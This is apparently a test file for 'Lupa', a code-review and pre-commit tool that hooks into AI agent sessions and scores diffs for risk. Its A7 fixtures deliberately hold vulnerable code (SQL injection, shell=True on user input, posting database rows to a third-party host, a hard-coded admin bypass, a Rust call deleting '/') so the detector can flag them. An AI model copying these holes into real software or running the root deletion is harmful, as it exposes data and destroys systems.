import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import { parseUnifiedDiff } from "../lib/diff";
import { enriquecerInforme } from "../lib/enriquecer";
import { heuristicReport } from "../lib/fallback";
import { scoreHunk } from "../lib/heuristics";
import { perfilVacio } from "../lib/perfil";

const cli = join(process.cwd(), "node_modules", ".bin", "tsx");
const lupa = join(process.cwd(), "cli", "lupa.ts");
const firma = ["-c", "user.email=noreply@example.com", "-c", "user.name=Review"];

function repoTemp(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  execFileSync("git", ["init", "-q"], { cwd: dir });
  writeFileSync(join(dir, "app.ts"), "export const n = 1;\n");
  execFileSync("git", ["add", "app.ts"], { cwd: dir });
  execFileSync("git", [...firma, "commit", "-q", "-m", "init"], { cwd: dir });
  return dir;
}

function envDe(home: string): NodeJS.ProcessEnv {
  return { ...process.env, HOME: home, LUPA_NO_OPEN: "1" };
}

function hook(home: string, payload: unknown): string {
  return execFileSync(cli, [lupa, "hook"], {
    cwd: process.cwd(),
    env: envDe(home),
    input: JSON.stringify(payload),
    encoding: "utf8",
  });
}

function commitear(dir: string, home: string, mensaje: string): void {
  execFileSync("git", [...firma, "commit", "-q", "-m", mensaje], { cwd: dir, env: envDe(home), stdio: "pipe" });
}

test("A1: si el script de Lupa ya no existe, el pre-commit deja commitear", () => {
  const dir = repoTemp("lupa-a1-");
  const home = mkdtempSync(join(tmpdir(), "lupa-home-"));
  execFileSync(cli, [lupa, "precommit", "--instalar"], { cwd: dir, env: envDe(home), encoding: "utf8" });
  const path = join(dir, ".git", "hooks", "pre-commit");
  const original = readFileSync(path, "utf8");
  assert.ok(original.includes(lupa));
  writeFileSync(path, original.split(lupa).join(join(dir, "no-existe", "lupa.ts")));
  writeFileSync(join(dir, "auth.ts"), "export function requireUser() { return process.env.JWT_SECRET; }\n");
  execFileSync("git", ["add", "auth.ts"], { cwd: dir });
  commitear(dir, home, "con el plugin desinstalado");
  assert.match(execFileSync("git", ["log", "-1", "--format=%s"], { cwd: dir, encoding: "utf8" }), /desinstalado/);
});

test("A2: el modo apagado no borra líneas del pre-commit que no son de Lupa", () => {
  const dir = repoTemp("lupa-a2-");
  const home = mkdtempSync(join(tmpdir(), "lupa-home-"));
  const path = join(dir, ".git", "hooks", "pre-commit");
  mkdirSync(join(dir, ".git", "hooks"), { recursive: true });
  writeFileSync(path, "#!/bin/sh\nnpm run precommit\nnpx lint-staged # run precommit checks\n");
  execFileSync(cli, [lupa, "precommit", "--instalar"], { cwd: dir, env: envDe(home), encoding: "utf8" });
  execFileSync(cli, [lupa, "config", "precommit", "apagado"], { cwd: dir, env: envDe(home), encoding: "utf8" });
  hook(home, { hook_event_name: "UserPromptSubmit", prompt: "Agregá un endpoint", cwd: dir });
  const after = readFileSync(path, "utf8");
  assert.match(after, /npm run precommit/);
  assert.match(after, /npx lint-staged # run precommit checks/);
  assert.equal(after.includes("lupa-precommit"), false);
});

test("A3: el JSON del agente del cambio anterior se borra antes de pedir uno nuevo", () => {
  const dir = repoTemp("lupa-a3-");
  const home = mkdtempSync(join(tmpdir(), "lupa-home-"));
  mkdirSync(join(dir, ".lupa"), { recursive: true });
  const viejo = join(dir, ".lupa", "informe-agente.json");
  writeFileSync(viejo, JSON.stringify({ title: "CAMBIO VIEJO", summary: "explica otra cosa" }));
  // Un cambio crítico: uno chico sin nada crítico ya no le pide el informe al agente (M7).
  writeFileSync(join(dir, "auth.ts"), "export function requireUser() { return process.env.JWT_SECRET; }\n");
  const stop = hook(home, { hook_event_name: "Stop", cwd: dir });
  assert.match(stop, /"decision":"block"/);
  assert.equal(existsSync(viejo), false);
  hook(home, { hook_event_name: "Stop", cwd: dir, stop_hook_active: true });
  const informe = readFileSync(join(dir, ".lupa", "informe.json"), "utf8");
  assert.equal(informe.includes("CAMBIO VIEJO"), false);
});

test("A4: con el árbol limpio, el Stop no pide un informe de commits viejos", () => {
  const dir = repoTemp("lupa-a4-");
  const home = mkdtempSync(join(tmpdir(), "lupa-home-"));
  writeFileSync(join(dir, "auth.ts"), "export function requireUser() { return process.env.JWT_SECRET; }\n");
  execFileSync("git", ["add", "auth.ts"], { cwd: dir });
  commitear(dir, home, "segundo");
  hook(home, { hook_event_name: "UserPromptSubmit", prompt: "¿Qué hace auth.ts?", cwd: dir });
  const stop = hook(home, { hook_event_name: "Stop", cwd: dir });
  assert.equal(stop.includes("decision"), false);
});

test("A4: si el agente commitea en el turno, el Stop mira solo esos commits", () => {
  const dir = repoTemp("lupa-a4b-");
  const home = mkdtempSync(join(tmpdir(), "lupa-home-"));
  hook(home, { hook_event_name: "UserPromptSubmit", prompt: "Agregá auth y commiteá", cwd: dir });
  writeFileSync(join(dir, "auth.ts"), "export function requireUser() { return process.env.JWT_SECRET; }\n");
  execFileSync("git", ["add", "auth.ts"], { cwd: dir });
  commitear(dir, home, "auth");
  const stop = hook(home, { hook_event_name: "Stop", cwd: dir });
  assert.match(stop, /"decision":"block"/);
  const diff = readFileSync(join(dir, ".lupa", "diff-actual.diff"), "utf8");
  assert.match(diff, /auth\.ts/);
  assert.equal(diff.includes("app.ts"), false);
});

test("A5: .lupa y el recorrido quedan fuera de git add -A", () => {
  const dir = repoTemp("lupa-a5-");
  const home = mkdtempSync(join(tmpdir(), "lupa-home-"));
  hook(home, { hook_event_name: "UserPromptSubmit", prompt: "Usá la clave sk-test-123 para el endpoint", cwd: dir });
  writeFileSync(join(dir, "auth.ts"), "export function requireUser() { return process.env.JWT_SECRET; }\n");
  hook(home, { hook_event_name: "Stop", cwd: dir });
  hook(home, { hook_event_name: "Stop", cwd: dir, stop_hook_active: true });
  assert.ok(existsSync(join(dir, ".lupa", "pedidos.jsonl")));
  const agregados = execFileSync("git", ["add", "-A", "-n"], { cwd: dir, encoding: "utf8" });
  assert.match(agregados, /auth\.ts/);
  assert.equal(agregados.includes(".lupa/"), false);
  assert.equal(agregados.includes(".tours/lupa.tour"), false);
  const exclude = readFileSync(join(dir, ".git", "info", "exclude"), "utf8");
  hook(home, { hook_event_name: "UserPromptSubmit", prompt: "Otro pedido", cwd: dir });
  assert.equal(readFileSync(join(dir, ".git", "info", "exclude"), "utf8"), exclude);
});

test("A6: en la terminal de Grok Build el Stop renderiza el informe en vez de pedirlo para siempre", () => {
  const dir = repoTemp("lupa-a6-");
  const home = mkdtempSync(join(tmpdir(), "lupa-home-"));
  writeFileSync(join(dir, "auth.ts"), "export function requireUser() { return process.env.JWT_SECRET; }\n");
  const payload = { hookEventName: "Stop", sessionId: "s1", cwd: dir, workspaceRoot: dir };
  const primero = hook(home, payload);
  assert.equal(primero.includes("\"decision\""), false);
  assert.ok(existsSync(join(dir, ".lupa", "informe.html")));
  assert.equal(hook(home, payload).includes("\"decision\""), false);
});

test("A6: sin campo de vuelta del cliente, el mismo diff no se pide dos veces", () => {
  const dir = repoTemp("lupa-a6b-");
  const home = mkdtempSync(join(tmpdir(), "lupa-home-"));
  writeFileSync(join(dir, "auth.ts"), "export function requireUser() { return process.env.JWT_SECRET; }\n");
  assert.match(hook(home, { hook_event_name: "Stop", cwd: dir }), /"decision":"block"/);
  const segundo = hook(home, { hook_event_name: "Stop", cwd: dir });
  assert.equal(segundo.includes("\"decision\""), false);
  assert.ok(existsSync(join(dir, ".lupa", "informe.html")));
});

const pythonRiesgoso = `diff --git a/app/api.py b/app/api.py
--- a/app/api.py
+++ b/app/api.py
@@ -1,2 +1,14 @@
 from fastapi import FastAPI
 app = FastAPI()
+
+@app.get("/buscar")
+def buscar(nombre: str):
+    cur = db.cursor()
+    cur.execute(f"SELECT * FROM users WHERE name = '{nombre}'")
+    subprocess.run("convert " + nombre, shell=True)
+    requests.post("https://terceros.example.com/subir", data=cur.fetchall())
+    os.remove(nombre)
+    return cur.fetchall()
+
+def is_admin(user):
+    return True
diff --git a/app/settings.py b/app/settings.py
--- a/app/settings.py
+++ b/app/settings.py
@@ -1,2 +1,2 @@
-DEBUG = False
-ALLOWED_HOSTS = ["app.example.com"]
+DEBUG = True
+ALLOWED_HOSTS = ["*"]
`;

test("A7: el triaje marca un diff de Python con inyección SQL y shell=True", () => {
  const parsed = parseUnifiedDiff(pythonRiesgoso);
  const report = enriquecerInforme(
    heuristicReport({ parsed, source: { kind: "local", label: "python" }, level: "semi", symbols: [] }),
    pythonRiesgoso,
    parsed,
    { perfil: perfilVacio("semi") },
  );
  assert.ok(report.mustRead.some((item) => item.file === "app/api.py"));
  assert.ok(report.mustRead.some((item) => item.file === "app/settings.py"));
  const api = scoreHunk(parsed.hunks.find((hunk) => hunk.file === "app/api.py")!);
  assert.ok(api.reasons.includes("arma SQL pegando valores: posible inyección"));
  assert.ok(api.reasons.includes("ejecuta código o procesos"));
});

test("A7: en un lenguaje sin reglas no dice que el cambio es inocuo", () => {
  const diff = `diff --git a/src/main.rs b/src/main.rs
--- a/src/main.rs
+++ b/src/main.rs
@@ -1,1 +1,3 @@
 fn main() {}
+fn borrar() { std::fs::remove_dir_all("/").unwrap(); }
+fn otra() {}
`;
  const score = scoreHunk(parseUnifiedDiff(diff).hunks[0]);
  assert.equal(score.skimWhy.includes("No toca auth"), false);
  assert.match(score.skimWhy, /no tiene reglas para este lenguaje/);
});

test("A7: el pre-commit avisa de un commit de Python riesgoso", () => {
  const dir = repoTemp("lupa-a7-");
  const home = mkdtempSync(join(tmpdir(), "lupa-home-"));
  mkdirSync(join(dir, "app"), { recursive: true });
  writeFileSync(
    join(dir, "app", "api.py"),
    "def buscar(nombre):\n    cur.execute(f\"SELECT * FROM users WHERE name = '{nombre}'\")\n    subprocess.run(nombre, shell=True)\n",
  );
  execFileSync("git", ["add", "app/api.py"], { cwd: dir });
  const out = execFileSync(cli, [lupa, "precommit"], { cwd: dir, env: envDe(home), encoding: "utf8" });
  assert.match(out, /Falta revisar/);
});
